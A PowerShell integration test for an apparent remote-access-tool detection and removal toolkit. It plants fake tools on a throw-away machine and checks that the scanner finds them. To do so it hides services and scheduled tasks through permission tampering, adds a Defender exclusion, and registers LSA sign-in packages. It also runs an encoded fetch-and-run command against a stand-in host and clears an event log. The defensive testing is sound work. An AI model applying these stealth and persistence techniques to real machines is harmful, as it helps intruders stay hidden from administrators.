#Requires -Version 5.1
<#
.SYNOPSIS
    End-to-end test for a THROW-AWAY Windows machine (GitHub Actions runner or a VM).
    Plants harmless fake remote tools, then runs scan, preview, removal and verify
    against them. The fakes are copies of ping.exe and never talk to anyone.

    Refuses to run unless RMMTK_THROWAWAY_PC=yes, because it creates and removes
    services, tasks and registry entries.
#>
$ErrorActionPreference = 'Stop'
if ($env:RMMTK_THROWAWAY_PC -ne 'yes') { throw 'Only for throw-away machines. Set RMMTK_THROWAWAY_PC=yes to run it.' }
$root = Split-Path -Parent $PSScriptRoot
$outRoot = Join-Path $env:TEMP 'rmmtk-it'; Remove-Item $outRoot -Recurse -Force -ErrorAction SilentlyContinue
$script:fail = 0
Import-Module (Join-Path $root 'lib\RMMToolkit.Common.psm1') -DisableNameChecking
function Check($Ok, [string]$Name) { if ($Ok) { Write-Host "PASS  $Name" -ForegroundColor Green } else { Write-Host "FAIL  $Name" -ForegroundColor Red; $script:fail++ } }
function Invoke-Toolkit([string]$Script, [string]$Arguments) {
    $progress = Join-Path $env:TEMP "rmmtk-progress-$([guid]::NewGuid().ToString('N')).txt"
    $before = @(Get-ChildItem $outRoot -Directory -ErrorAction SilentlyContinue | ForEach-Object { $_.Name })
    $sw = [Diagnostics.Stopwatch]::StartNew()
    $ErrorActionPreference = 'Continue'     # error text of the script under test must not stop the test itself
    $text = & powershell.exe -NoProfile -ExecutionPolicy Bypass -Command "& '$root\$Script' -OutputRoot '$outRoot' -ProgressFile '$progress' $Arguments; exit `$LASTEXITCODE" 2>&1 | ForEach-Object { "$_" }
    $code = $LASTEXITCODE
    $dir = Get-ChildItem $outRoot -Directory | Where-Object { $before -notcontains $_.Name } | Select-Object -First 1
    $file = Join-Path $dir.FullName 'result.json'
    $r = if (Test-Path $file) { Get-Content -Raw $file | ConvertFrom-Json }
    Write-Host "`n===== $Script $Arguments -> exit $code, $([int]$sw.Elapsed.TotalSeconds) s ====="
    $text | Where-Object { $_ -match 'Exception|At .*:\d+ char|cannot |Cannot |FullyQualifiedErrorId|CategoryInfo' } | Select-Object -First 30 | ForEach-Object { Write-Host "  !! $_" }
    [pscustomobject]@{ Exit = $code; Text = $text; Result = $r; Dir = $dir.FullName; Progress = @(Get-Content $progress -ErrorAction SilentlyContinue); Errors = @($text | Where-Object { $_ -match 'FullyQualifiedErrorId' }).Count }
}

. (Join-Path $PSScriptRoot 'UseWindow.ps1')

# ---------------------------------------------------------------------------
# Plant the fakes
# ---------------------------------------------------------------------------
$pf86 = ${env:ProgramFiles(x86)}; $pf = $env:ProgramFiles; $ping = "$env:SystemRoot\System32\PING.EXE"
$fake = { param($dir, $name) New-Item -ItemType Directory -Path $dir -Force | Out-Null; Copy-Item $ping (Join-Path $dir $name); Join-Path $dir $name }
$start = { param($exe) Start-Process $exe -ArgumentList '-t', '127.0.0.1' -WindowStyle Hidden -PassThru }
$q = '?e=Access&y=Guest&h={0}&p=8041&s={1}&k=BgIAAACkAABSU0ExAAgAAAEAAQD&c=Test&c=&t='

$scDir = "$pf86\ScreenConnect Client (0123456789abcdef)"
$svcExe = & $fake $scDir 'ScreenConnect.ClientService.exe'
New-Service -Name 'ScreenConnect Client (0123456789abcdef)' -BinaryPathName "`"$svcExe`" `"$($q -f 'relay.example.test', '11111111-2222-3333-4444-555555555555')`"" -StartupType Automatic | Out-Null
$p1 = & $start (& $fake $scDir 'ScreenConnect.WindowsClient.exe')
$rbDir = "$pf86\Support Helper (fedcba9876543210)"
$svcExe2 = & $fake $rbDir 'Helper.ClientService.exe'
New-Service -Name 'Support Helper (fedcba9876543210)' -BinaryPathName "`"$svcExe2`" `"$($q -f 'bad.example.test', '99999999-2222-3333-4444-555555555555')`"" -StartupType Automatic | Out-Null

$meshDir = "$pf\Mesh Agent"
$mesh = & $fake $meshDir 'MeshAgent.exe'
"MeshName=x`r`nMeshServer=wss://mesh.example.test:443/agent.ashx`r`n" | Set-Content "$meshDir\MeshAgent.msh"
New-Service -Name 'Mesh Agent' -BinaryPathName "`"$mesh`"" -StartupType Automatic | Out-Null
$p2 = & $start $mesh
New-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -Name 'HelperUpdate' -Value "`"$mesh`" -run" -Force | Out-Null
Register-ScheduledTask -TaskName 'Helper Update' -Action (New-ScheduledTaskAction -Execute $mesh -Argument '-task') -Trigger (New-ScheduledTaskTrigger -AtLogOn) | Out-Null
$un = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\MeshFake'; New-Item $un -Force | Out-Null
foreach ($kv in @{ DisplayName = 'Mesh Agent'; UninstallString = "$env:TEMP\evil.exe /S"; InstallLocation = $meshDir }.GetEnumerator()) { New-ItemProperty $un -Name $kv.Key -Value $kv.Value | Out-Null }
New-ItemProperty $un -Name SystemComponent -Value 1 -PropertyType DWord | Out-Null
New-Item 'HKLM:\SYSTEM\CurrentControlSet\Control\SafeBoot\Network\Mesh Agent' -Force | Out-Null
# Two real services that start each other again within a second. One may not be changed by administrators, the other hides from them.
$guard = "$meshDir\MeshGuard.exe"
Add-Type -OutputType ConsoleApplication -OutputAssembly $guard -ReferencedAssemblies System.ServiceProcess -TypeDefinition @'
using System; using System.ServiceProcess; using System.Threading;
public class Guard : ServiceBase {
    string other; Thread t; volatile bool stop;
    public Guard(string name, string peer) { ServiceName = name; other = peer; CanStop = true; }
    protected override void OnStart(string[] a) { t = new Thread(Run); t.IsBackground = true; t.Start(); }
    protected override void OnStop() { stop = true; }
    void Run() { while (!stop) { try { using (var c = new ServiceController(other)) if (c.Status == ServiceControllerStatus.Stopped) c.Start(); } catch { } Thread.Sleep(300); } }
    public static void Main(string[] a) { ServiceBase.Run(new Guard(a[0], a[1])); }
}
'@
foreach ($pair in @('Mesh Agent Guard A', 'Mesh Agent Guard B'), @('Mesh Agent Guard B', 'Mesh Agent Guard A')) {
    New-Service -Name $pair[0] -BinaryPathName "`"$guard`" `"$($pair[0])`" `"$($pair[1])`"" -StartupType Automatic | Out-Null
    & sc.exe failure $pair[0] reset= 0 actions= restart/500/restart/500/restart/500 | Out-Null
    Start-Service $pair[0]
}
& sc.exe sdset 'Mesh Agent Guard A' 'D:(D;;DCWPWDWO;;;BA)(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCLCSWRPLOCRRC;;;BA)(A;;CCLCSWLOCRRC;;;IU)(A;;CCLCSWLOCRRC;;;SU)' | Write-Host
& sc.exe sdset 'Mesh Agent Guard B' 'D:(D;;DCLCWPDTSD;;;IU)(D;;DCLCWPDTSD;;;SU)(D;;DCLCWPDTSD;;;BA)(A;;CCLCSWLOCRRC;;;IU)(A;;CCLCSWLOCRRC;;;SU)(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)' | Write-Host
Write-Host "Guard B is $(if (Get-Service 'Mesh Agent Guard B' -ErrorAction SilentlyContinue) { 'visible' } else { 'hidden' }) for Get-Service"
# A scheduled task without its permissions value: it runs, but Task Scheduler no longer shows it. Only SYSTEM may do that, so another task does it.
Register-ScheduledTask -TaskName 'Mesh Watch' -TaskPath '\Helper\' -Action (New-ScheduledTaskAction -Execute $mesh -Argument '-watch') -Trigger (New-ScheduledTaskTrigger -Daily -At 3am) -User SYSTEM | Out-Null
$tree = 'SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree'
Register-ScheduledTask -TaskName 'rmmtk-hide' -Action (New-ScheduledTaskAction -Execute reg.exe -Argument "delete `"HKLM\$tree\Helper\Mesh Watch`" /v SD /f") -User SYSTEM | Out-Null
Start-ScheduledTask 'rmmtk-hide'; for ($i = 0; $i -lt 20 -and (Get-ItemProperty "HKLM:\$tree\Helper\Mesh Watch").PSObject.Properties['SD']; $i++) { Start-Sleep -Milliseconds 500 }
Unregister-ScheduledTask 'rmmtk-hide' -Confirm:$false
Write-Host "Task 'Mesh Watch' is $(if (Get-ScheduledTask 'Mesh Watch' -ErrorAction SilentlyContinue) { 'visible' } else { 'hidden' }) for Get-ScheduledTask"
# The registry must say the same as Windows about every task that starts a program
$wrong = @(foreach ($t in (Get-ScheduledTask | Where-Object { $_.Actions.Count -eq 1 -and $_.Actions[0].CimClass.CimClassName -eq 'MSFT_TaskExecAction' })) {
    $id = (Get-ItemProperty -LiteralPath "HKLM:\$tree$($t.TaskPath)$($t.TaskName)" -ErrorAction SilentlyContinue).Id; if (-not $id) { continue }
    $says = @(ConvertFrom-TaskActions (Get-RegValues HKLM "SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tasks\$id")['Actions']) -join '|'
    if ($says -ne "$($t.Actions[0].Execute) $($t.Actions[0].Arguments)".Trim()) { "$($t.TaskName): '$says'" }
})
Check ($wrong.Count -eq 0) "tasks: the registry reader agrees with Windows ($(@($wrong | Select-Object -First 3) -join '; '))"
# A folder only Windows itself may change, with a link inside
$lock = "$meshDir\locked"; New-Item -ItemType Directory $lock -Force | Out-Null; 'x' | Set-Content "$lock\data.db"
New-Item -ItemType Directory "$env:SystemDrive\rmmtk-linked2" -Force | Out-Null; 'keep' | Set-Content "$env:SystemDrive\rmmtk-linked2\c.txt"
New-Item -ItemType Junction -Path "$lock\link" -Value "$env:SystemDrive\rmmtk-linked2" | Out-Null
$aclBefore = (Get-Acl "$env:SystemDrive\rmmtk-linked2\c.txt").Sddl
& icacls.exe $lock /inheritance:r /grant '*S-1-5-18:(OI)(CI)F' '*S-1-1-0:(OI)(CI)RX' /q | Out-Null; & icacls.exe "$lock\data.db" /inheritance:r /grant '*S-1-5-18:F' '*S-1-1-0:RX' /q | Out-Null
& icacls.exe $lock /setowner '*S-1-5-18' /q | Out-Null; & icacls.exe "$lock\data.db" /setowner '*S-1-5-18' /q | Out-Null

# What Windows remembers about it
$guid = '{5D6B4A5C-1B0E-4C58-9C5B-6A1E7C0D9F11}'; $guidKeep = '{5D6B4A5C-1B0E-4C58-9C5B-6A1E7C0D9F12}'
$reg = { param($key, $values) [void](New-Item "Registry::$key" -Force); foreach ($v in $values.GetEnumerator()) { if ($v.Key) { New-ItemProperty -LiteralPath "Registry::$key" -Name $v.Key -Value $v.Value -Force | Out-Null } else { Set-Item -LiteralPath "Registry::$key" -Value $v.Value } } }
$lm = 'HKEY_LOCAL_MACHINE'; $cls = "$lm\SOFTWARE\Classes"; $cv = "$lm\SOFTWARE\Microsoft\Windows\CurrentVersion"
New-NetFirewallRule -Name 'rmmtk-mesh' -DisplayName 'Helper' -Direction Inbound -Program $mesh -Action Allow | Out-Null
New-NetFirewallRule -Name 'rmmtk-keep' -DisplayName 'Mesh Agent look-alike' -Direction Inbound -Program "$pf\Other\other.exe" -Action Allow | Out-Null
& $reg "$cls\meshlink\shell\open\command" @{ '' = "`"$mesh`" `"%1`"" }; & $reg "$cls\.meshlink" @{ '' = 'meshlink' }
& $reg "$cls\CLSID\$guid\InprocServer32" @{ '' = "$meshDir\provider.dll" }; & $reg "$cv\Authentication\Credential Providers\$guid" @{ '' = 'Mesh sign-in' }
& $reg "$cls\CLSID\$guidKeep\InprocServer32" @{ '' = "$pf\Other\other.dll" }
& $reg "$cv\App Paths\meshlink.exe" @{ '' = $mesh }
& $reg "$lm\SYSTEM\CurrentControlSet\Services\EventLog\Application\Mesh Agent" @{ EventMessageFile = $mesh }
& $reg "$lm\SOFTWARE\Open Source\Mesh Agent" @{ x = '1' }; & $reg "$lm\SOFTWARE\Open Source\Something Else" @{ x = '1' }
$menu = "$env:ProgramData\Microsoft\Windows\Start Menu\Programs\Helper Tools"; New-Item -ItemType Directory $menu -Force | Out-Null
$sh = New-Object -ComObject WScript.Shell; $l = $sh.CreateShortcut("$menu\Helper.lnk"); $l.TargetPath = $mesh; $l.Save()
# Starts through a shortcut instead of naming the program
$l = $sh.CreateShortcut("$env:ProgramData\rmmtk-start.lnk"); $l.TargetPath = $mesh; $l.Arguments = '-hidden'; $l.Save()
New-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -Name 'Notes' -Value "$env:ProgramData\rmmtk-start.lnk /min" -Force | Out-Null
$defender = try { Add-MpPreference -ExclusionPath $meshDir -ErrorAction Stop; [bool]@((Get-MpPreference).ExclusionPath -contains $meshDir).Count } catch { $false }
Write-Host "Defender exclusion planted: $defender"
# ScreenConnect's own link handler and sign-in add-on
& $reg "$cls\sc-0123456789abcdef\shell\open\command" @{ '' = "`"$scDir\ScreenConnect.WindowsClient.exe`" `"%1`"" }
& $reg "$cls\sc-fedcba9876543210\shell\open\command" @{ '' = "`"$rbDir\Helper.WindowsClient.exe`" `"%1`"" }
$guidSc = '{6FF59A85-BC37-4CD4-0123-456789ABCDEF}'
& $reg "$cls\CLSID\$guidSc\InprocServer32" @{ '' = "$scDir\ScreenConnect.WindowsCredentialProvider.dll" }; & $reg "$cv\Authentication\Credential Providers\$guidSc" @{ '' = 'ScreenConnect Credential Provider' }
# ... and the sign-in entries Windows reads at every start, as full paths: one of each client, and one a client left behind that is long gone
$lsaKey = 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa'; $lsaWas = @((Get-ItemProperty $lsaKey).'Authentication Packages'); $deadDir = "$env:ProgramData\ScreenConnect Client (00112233445566aa)"
$lsa1 = "$scDir\ScreenConnect.WindowsAuthenticationPackage.dll"; $lsa2 = "$rbDir\Helper.WindowsAuthenticationPackage.dll"; $lsa3 = "$pf86\ScreenConnect Client (00112233445566aa)\ScreenConnect.WindowsAuthenticationPackage.dll"
Set-ItemProperty $lsaKey 'Authentication Packages' -Value ([string[]](@($lsa1, $lsa3) + $lsaWas + $lsa2)) -Type MultiString
New-Item -ItemType Directory $deadDir | Out-Null; 'x' | Set-Content "$deadDir\user.config"
$getLsa = { @((Get-ItemProperty $lsaKey).'Authentication Packages') -join '|' }

# Another user who isn't signed in and has the tool in their startup entries
$other = 'rmmtk-other'; $pw = (New-Object Net.NetworkCredential('', ('Aa1!' + [guid]::NewGuid().ToString('N')))).SecurePassword
$otherSid = ''; $otherDir = ''
try {
    New-LocalUser $other -Password $pw -ErrorAction Stop | Out-Null
    Start-Process cmd.exe -ArgumentList '/c exit' -Credential (New-Object Management.Automation.PSCredential($other, $pw)) -LoadUserProfile -WorkingDirectory $env:SystemRoot -Wait -WindowStyle Hidden
    $otherSid = (Get-LocalUser $other).SID.Value; $otherDir = (Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList\$otherSid").ProfileImagePath
    for ($i = 0; $i -lt 20 -and (Test-Path "Registry::HKEY_USERS\$otherSid"); $i++) { Start-Sleep -Milliseconds 500 }
    & reg.exe load HKU\rmmtk-plant "$otherDir\NTUSER.DAT" | Out-Null
    & reg.exe add 'HKU\rmmtk-plant\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' /v HelperOther /d "\`"$mesh\`" -user" /f | Out-Null
    & reg.exe add 'HKU\rmmtk-plant\SOFTWARE\Open Source\Mesh Agent' /v x /d 1 /f | Out-Null
    [GC]::Collect(); & reg.exe unload HKU\rmmtk-plant | Out-Null
} catch { Write-Host "  second user: $($_.Exception.Message)"; $otherSid = '' }
function Read-OtherUser {
    # What that user's own registry says, or $null when it can't be opened
    & reg.exe load HKU\rmmtk-look "$otherDir\NTUSER.DAT" *> $null
    if ($LASTEXITCODE) { return $null }
    $t = "$(& reg.exe query HKU\rmmtk-look\SOFTWARE\Microsoft\Windows\CurrentVersion\Run 2>$null) | $(& reg.exe query 'HKU\rmmtk-look\SOFTWARE\Open Source' 2>$null)"
    & reg.exe unload HKU\rmmtk-look *> $null
    return $t
}
Write-Host "Second user: '$otherSid' $(if ($otherSid) { Read-OtherUser })"

# Things that must survive: a folder with a similar name, and data behind a link inside the tool's folder
$keep = "$pf\Mesh Agent Backup"; New-Item -ItemType Directory $keep -Force | Out-Null; 'keep' | Set-Content "$keep\a.txt"
$linked = "$env:SystemDrive\rmmtk-linked"; New-Item -ItemType Directory $linked -Force | Out-Null; 'keep' | Set-Content "$linked\b.txt"
New-Item -ItemType Junction -Path "$meshDir\link" -Value $linked | Out-Null

# A renamed copy: the file says AnyDesk, its name says invitation
$down = "$env:USERPROFILE\Downloads"; New-Item -ItemType Directory $down -Force | Out-Null
$inv = "$down\Party_Invitation.exe"
Add-Type -OutputType ConsoleApplication -OutputAssembly $inv -TypeDefinition '[assembly: System.Reflection.AssemblyProduct("AnyDesk")] [assembly: System.Reflection.AssemblyTitle("AnyDesk")] public class P { public static void Main() { System.Threading.Thread.Sleep(600000); } }'
$p3 = Start-Process $inv -WindowStyle Hidden -PassThru
New-Item -ItemType Directory "$env:ProgramData\AnyDesk" -Force | Out-Null
[IO.File]::WriteAllText("$env:ProgramData\AnyDesk\connection_trace.txt", "Incoming `t$((Get-Date).AddDays(-1).ToString('yyyy-MM-dd, HH:mm')) `tPasswd `t123456789 `t123456789`r`n", (New-Object Text.UnicodeEncoding($false, $false)))
$cat = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\DomotzFake'; New-Item $cat -Force | Out-Null; New-ItemProperty $cat -Name DisplayName -Value 'Domotz Pro' | Out-Null
'x' | Set-Content "$env:PUBLIC\HideUL_x64.exe"
# The same inside a zip, directly between the users' folders, and a harmless zip in the downloads
$zipBad = "$(Split-Path $env:PUBLIC)\rmmtk-set.zip"; $zipGood = "$down\rmmtk-photos.zip"; $zipIn = New-Item -ItemType Directory (Join-Path $env:TEMP 'rmmtk-zip') -Force
'x' | Set-Content "$zipIn\HideUL.exe"; 'x' | Set-Content "$zipIn\photo.jpg"
Compress-Archive -Path "$zipIn\*" -DestinationPath $zipBad -Force; Compress-Archive -Path "$zipIn\photo.jpg" -DestinationPath $zipGood -Force
Remove-Item -LiteralPath $zipIn -Recurse -Force      # only the zips stay, or the scan finds the loose copy too
# ScreenConnect's own log, in the words of a real client: who connected, what they sent and ran, and network errors in between
if (-not [Diagnostics.EventLog]::SourceExists('ScreenConnect')) { New-EventLog -LogName Application -Source ScreenConnect }
$scSay = { param($id, $text) Write-EventLog -LogName Application -Source ScreenConnect -EventId $id -EntryType Information -Message "$text`r`n`r`nVersion: 26.7.9.9792`r`nExecutable Path: $scDir\ScreenConnect.ClientService.exe`r`nRelay Server: relay://relay.example.test:443/`r`nInstance Fingerprint: 0123456789abcdef"; Start-Sleep -Milliseconds 20 }
& $scSay 20 'Network connection to host created successfully'
& $scSay 100 'Pat Sample Connected'
& $scSay 201 "Transferred files with action 'Run':`r`nMouseHiderGUI.exe"
& $scSay 201 "Dropping files from remote machine:`r`nMouseHiderGUI.exe"
& $scSay 201 "Transferred files with action 'RunSilentElevated':`r`nScreenConnect.ClientSetup (4).msi"
# Two scripts a visitor ran, where ScreenConnect puts them: one is gone and only Windows' own log still has it, one still lies there from the day before
$visitDir = "$env:SystemRoot\Temp\ScreenConnect\26.7.9.9792"; New-Item -ItemType Directory $visitDir -Force | Out-Null; $visit1 = "$visitDir\0f0f0f0f-1111-2222-3333-444444444444run.ps1"; $visit2 = "$visitDir\0f0f0f0f-1111-2222-3333-555555555555run.cmd"
@('#!ps', '$from = ''https://files.example.test/tool.exe''', '$size = [System.Runtime.InteropServices.Marshal]::SizeOf([type][int])', 'try { Invoke-WebRequest $from -OutFile "$env:TEMP\rmmtk-tool.exe" -TimeoutSec 3 -UseBasicParsing } catch { }') | Set-Content $visit1
& powershell.exe -NoProfile -ExecutionPolicy Bypass -File $visit1; Remove-Item -LiteralPath $visit1 -Force
# And a hidden command line: fetch and run, from an address that doesn't exist
& powershell.exe -NoProfile -EncodedCommand ([Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('try { iwr https://hidden.example.test/a -UseBasicParsing -TimeoutSec 3 | iex } catch { }')))
"@echo off`r`nnet view" | Set-Content $visit2; (Get-Item $visit2).CreationTime = (Get-Date).AddDays(-1)
& $scSay 200 'Executed command of length: 406'
& wevtutil.exe cl Setup
& $scSay 20 'System.Net.Sockets.SocketException (0x80004005): A connection attempt failed because the connected party did not properly respond after a period of time'
& $scSay 101 'Pat Sample Disconnected'
# Two that were used once and deleted again: only Windows' own records still know them
$ranDir = "$env:PUBLIC\rmmtk-ran"; New-Item -ItemType Directory $ranDir -Force | Out-Null
foreach ($n in 'WebBrowserPassView', 'Supremo') {
    Add-Type -OutputType ConsoleApplication -OutputAssembly "$ranDir\$n.exe" -TypeDefinition "[assembly: System.Reflection.AssemblyProduct(`"$n`")] public class P$n { public static void Main() { System.Threading.Thread.Sleep(1500); } }"
    Start-Process "$ranDir\$n.exe" -WindowStyle Hidden -Wait
}
Remove-Item $ranDir -Recurse -Force
# GitHub's machines have no desktop user, so the note Windows makes for a double-click is written here: name with every letter moved by 13, time at offset 60
$ua = 'HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}\Count'; if (-not (Test-Path $ua)) { New-Item $ua -Force | Out-Null }
[byte[]]$note = @(0) * 60 + [BitConverter]::GetBytes([long](Get-Date).AddMinutes(-20).ToFileTime()) + @(0, 0, 0, 0)
foreach ($n in 'WebBrowserPassView', 'Supremo') {
    $moved = -join ("$ranDir\$n.exe".ToCharArray() | ForEach-Object { $c = [int]$_; if ($c -ge 65 -and $c -le 90) { [char](65 + ($c - 52) % 26) } elseif ($c -ge 97 -and $c -le 122) { [char](97 + ($c - 84) % 26) } else { $_ } })
    New-ItemProperty $ua -Name $moved -Value $note -PropertyType Binary -Force | Out-Null
}
Start-Sleep 2
$known = @(foreach ($s in 'bam', 'dam') { foreach ($k in (Get-ChildItem "HKLM:\SYSTEM\CurrentControlSet\Services\$s\State\UserSettings" -ErrorAction SilentlyContinue)) { $k.GetValueNames() | Where-Object { $_ -match 'rmmtk-ran' } } }) + @(Get-ChildItem "$env:SystemRoot\Prefetch" -Filter '*.pf' -ErrorAction SilentlyContinue | Where-Object { $_.Name -match '^(WEBBROWSERPASSVIEW|SUPREMO)' } | ForEach-Object { $_.Name })
Write-Host "Windows itself recorded of the deleted programs: $($known -join ', ')"

# ---------------------------------------------------------------------------
# Scan
# ---------------------------------------------------------------------------
$t = Invoke-Toolkit 'RMM-Triage.ps1' '-IncludeBrowser'
$t.Text | Select-Object -First 400 | ForEach-Object { Write-Host "  $_" }
$r = $t.Result
Check ($t.Exit -eq 2) 'scan: exit 2 (high findings)'
Check ($t.Errors -eq 0) 'scan: no PowerShell errors'
Check (@($r.Instances).Count -eq 2) 'scan: both ScreenConnect clients found'
Check (@($r.Instances | Where-Object { $_.Id -eq 'fedcba9876543210' -and $_.CallbackHost -eq 'bad.example.test' }).Count -eq 1) 'scan: rebranded client recognised, with its address'
$x = @($r.Tools | Where-Object { $_.Key -like 'sc:*' })
Check ($x.Count -eq 1 -and $x[0].Key -eq 'sc:00112233445566aa' -and ($x[0].Items -join ' ') -match 'Folder: ' -and ($x[0].Items -join ' ') -match 'Windows sign-in entry: ') "scan: what a client that is gone left behind can be picked ($($x[0].Items -join '; '))"
$m = $r.Tools | Where-Object Key -eq 'meshagent'
Check ([bool]$m -and $m.Severity -eq 'High' -and $m.Why -match 'hidden') 'scan: MeshAgent High because it is hidden'
Check ([bool]$m -and $m.Why -match 'hides its service' -and ($m.Items -join ' ') -match 'Mesh Agent Guard B') 'scan: finds the service that hides from the service list'
Check (@($r.Findings | Where-Object { $_.Category -eq 'Hiding' -and $_.Title -match 'Service hides' }).Count -eq 1) "scan: no other service is called hidden ($(@($r.Findings | Where-Object { $_.Title -match 'Service hides' } | ForEach-Object { $_.Title }) -join '; '))"
Check ([bool]$m -and $m.Why -match 'hides its scheduled task' -and ($m.Items -join ' ') -match 'Mesh Watch') 'scan: finds the scheduled task that hides'
Check (($m.Items -join ' ') -match 'CurrentVersion\\Run\\Notes') 'scan: follows a startup entry through a shortcut'
Check (@($r.Findings | Where-Object { $_.Title -match 'Scheduled task hides' }).Count -eq 1) 'scan: no other task is called hidden'
if ($otherSid) {
    Check (($m.Items -join ' ') -match 'HelperOther') 'scan: startup entry of a user who is not signed in'
    Check (-not (Test-Path "Registry::HKEY_USERS\$otherSid.rmmtk")) 'scan: closes that user''s registry again'
}
Check ([bool]$m -and $m.Controller -match 'mesh\.example\.test') 'scan: MeshAgent controller read'
Check ([bool]$m -and $m.Why -match 'Safe Mode') 'scan: Safe Mode start noticed'
$a = $r.Tools | Where-Object Key -eq 'anydesk'
Check ([bool]$a -and $a.Severity -eq 'High' -and $a.Why -match 'renamed') 'scan: renamed AnyDesk recognised'
Check (@($r.Findings | Where-Object { $_.Category -eq 'Download' -and $_.Title -match 'Party_Invitation' -and $_.Severity -eq 'High' }).Count -eq 1) 'scan: bait download reported'
Check (@($r.Tools | Where-Object { $_.Name -match 'Domotz' -and -not $_.Removable }).Count -eq 1) 'scan: less common tool from the catalog, report only'
Check (@($r.Sessions | Where-Object { $_.Tool -eq 'AnyDesk' -and $_.Who -match '123456789' }).Count -eq 1) 'scan: AnyDesk session history'
Check (@($r.Findings | Where-Object { $_.Category -eq 'Hiding' -and $_.Title -match 'HideUL' }).Count -ge 1) 'scan: hiding tool found'
Check (@($r.Findings | Where-Object { $_.Past -and $_.Severity -eq 'Medium' -and $_.Title -match 'installed more ScreenConnect clients: ScreenConnect\.ClientSetup \(4\)\.msi, by Pat Sample' }).Count -eq 1) 'triage: a visitor who installs more clients is named'
$v = @($r.Findings | Where-Object { $_.Title -match 'Visitors ran' }); $v | ForEach-Object { Write-Host "  [$($_.Severity)] $($_.Title) | $($_.Detail)" }
Check ($v.Count -eq 1 -and $v[0].Severity -eq 'High' -and $v[0].Title -match 'ran 2 scripts' -and $v[0].Title -match 'net view; .*Invoke-WebRequest' -and $v[0].Detail -match 'by Pat Sample' -and $v[0].Detail -match 'files\.example\.test') 'scan: what the visitors ran, by whom and which address it talks to'
$v = Get-Content -Raw (Join-Path $t.Dir 'commands.txt') -ErrorAction SilentlyContinue; Check ($v -match 'rmmtk-tool\.exe' -and $v -match 'net view') 'scan: the whole text of these scripts is saved, also of the deleted one'
$v = @($r.Findings | Where-Object { $_.Title -match 'PowerShell ran something' }); $v | ForEach-Object { Write-Host "  [$($_.Severity)] $($_.Title) | $($_.Detail)" }
Check (@($v | Where-Object { $_.Severity -eq 'Low' -and $_.Title -match 'iwr https://hidden\.example\.test/a' }).Count -eq 1) 'scan: a hidden command line is made readable'
Check (@($r.Findings | Where-Object { $_.Title -match 'logs were emptied.*Setup' -and $_.Detail -match [regex]::Escape($env:USERNAME) }).Count -eq 1) "scan: tells that a log was emptied, and by whom ($(@($r.Findings | Where-Object { $_.Title -match 'logs were emptied' } | ForEach-Object { "$($_.Title) $($_.Detail)" }) -join '; '))"
Check (@($r.Findings | Where-Object { $_.Severity -eq 'High' -and $_.Title -match 'in a zip file: .*rmmtk-set\.zip' -and $_.Detail -match 'HideUL\.exe' -and $_.Fix.On }).Count -eq 1 -and -not @($r.Findings | Where-Object { $_.Title -match 'rmmtk-photos|directly in .*rmmtk-set' }).Count) 'scan: hiding tool found inside a zip, once; a harmless zip is left alone'
$seen = @($r.Sessions | Where-Object { $_.Tool -eq 'ScreenConnect' }); $seen | ForEach-Object { Write-Host "  $($_.Start) $($_.Kind) $($_.Who): $($_.How) ($($_.To))" }
Check ((@($seen | ForEach-Object { "$($_.Kind) $($_.Who)" } | Sort-Object) -join ',') -eq 'Command Pat Sample,File Pat Sample,File Pat Sample,Visit Pat Sample' -and @($seen | Where-Object { $_.To -match '\.example\.test' }).Count -eq 4) 'scan: ScreenConnect visitor, files and command, without the network errors'
Check (@($r.Findings | Where-Object { $_.Severity -eq 'High' -and $_.Title -match 'MouseHiderGUI\.exe, sent and run .* by Pat Sample' }).Count -eq 1) 'scan: names the helper program the visitor sent'
$lsaF = @($r.Findings | Where-Object { $_.Title -match 'sign-in add-on on the list' }); Check ($lsaF.Count -eq 1 -and $lsaF[0].Severity -eq 'Medium') 'scan: only the sign-in entry of the client that is gone is a finding'
Import-Csv (Join-Path $t.Dir 'programs-run.csv') | Group-Object Sources | ForEach-Object { Write-Host "  programs that ran, from $($_.Name): $($_.Count)" }
foreach ($n in 'WebBrowserPassView', 'Supremo') {
    $f = @($r.Findings | Where-Object { $_.Title -match $n }); $f | ForEach-Object { Write-Host "  [$($_.Severity)] $($_.Category): $($_.Title) | $($_.Detail)" }
    Check ($f.Count -eq 1 -and $f[0].Severity -eq $(if ($n -eq 'Supremo') { 'Low' } else { 'High' })) "scan: $n ran and was deleted"
}
Check (@($t.Progress | Where-Object { $_ -match '^P\|\d+\|' }).Count -gt 5 -and $t.Progress[-1] -match '^(P\|100|L\|)') 'scan: progress reported'
Check ((Get-Service 'Mesh Agent') -and (Test-Path $inv)) 'scan: changed nothing'
$ticked = @($r.Findings | Where-Object { $_.Fix -and $_.Fix.On }); $ticked | ForEach-Object { Write-Host "  TICKED $($_.Fix.Id) $($_.Title)" }
Check (@($ticked | Where-Object { $_.Title -match 'HideUL' }).Count -eq 1 -and -not @($ticked | Where-Object { $_.Title -match 'Mesh|Party_Invitation' }).Count) 'scan: hiding tool ticked; what goes with a remote tool is not ticked twice'
$fixIds = @($ticked | ForEach-Object { $_.Fix.Id }) -join ','
Check (@($r.Timeline | Where-Object { $_.Key -and $_.Source -eq 'Download' -and $_.Message -match 'Party_Invitation' }).Count -eq 1 -and @($r.Timeline | Where-Object { $_.Source -eq 'Remote tool arrived' -and $_.Message -eq 'ScreenConnect' }).Count -ge 1) 'scan: download and arrival are on the timeline'
Check (@($r.Story | Where-Object { $_ -match 'ScreenConnect was installed' }).Count -ge 1) "scan: tells what happened ($(@($r.Story) -join ' '))"
$abuse = Get-Content -Raw (Join-Path $t.Dir 'abuse-report.txt')
